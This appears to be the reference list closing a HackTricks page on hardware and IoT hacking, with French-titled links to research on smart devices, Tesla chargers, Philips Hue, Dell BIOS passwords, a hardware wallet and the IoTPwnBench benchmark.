- [5] [Comment un appareil intelligent à 20 $ m’a donné accès à votre domicile](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Maintenant, vous me voyez : maintenant, vous êtes piraté](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Exploitation du connecteur mural Tesla depuis son port de recharge - Partie 2 : contournement de la protection anti-rétrogradation](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Faites-le clignoter : exploitation à distance du pont Philips Hue](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS sur QEMU, partie 1 : dépaquetage](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Documentation du noyau Linux – dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS sur QEMU, partie 2 : débogage et correction](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Mots de passe du BIOS Dell : le chiffrement XOR faible permet une récupération depuis la mémoire flash SPI (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn – Outil de récupération des mots de passe du BIOS Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Se perfectionner en piratage matériel, partie 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Comment et pourquoi nous avons piraté le portefeuille matériel Cypherock : toute l’histoire](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README d’IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Scénarios et charges utiles des appareils natifs IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Guide de correction des jumeaux et de compilation du micrologiciel IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Script de sélection de compilation IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Piratage du My Arcade Contra Pocket Player - Partie II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
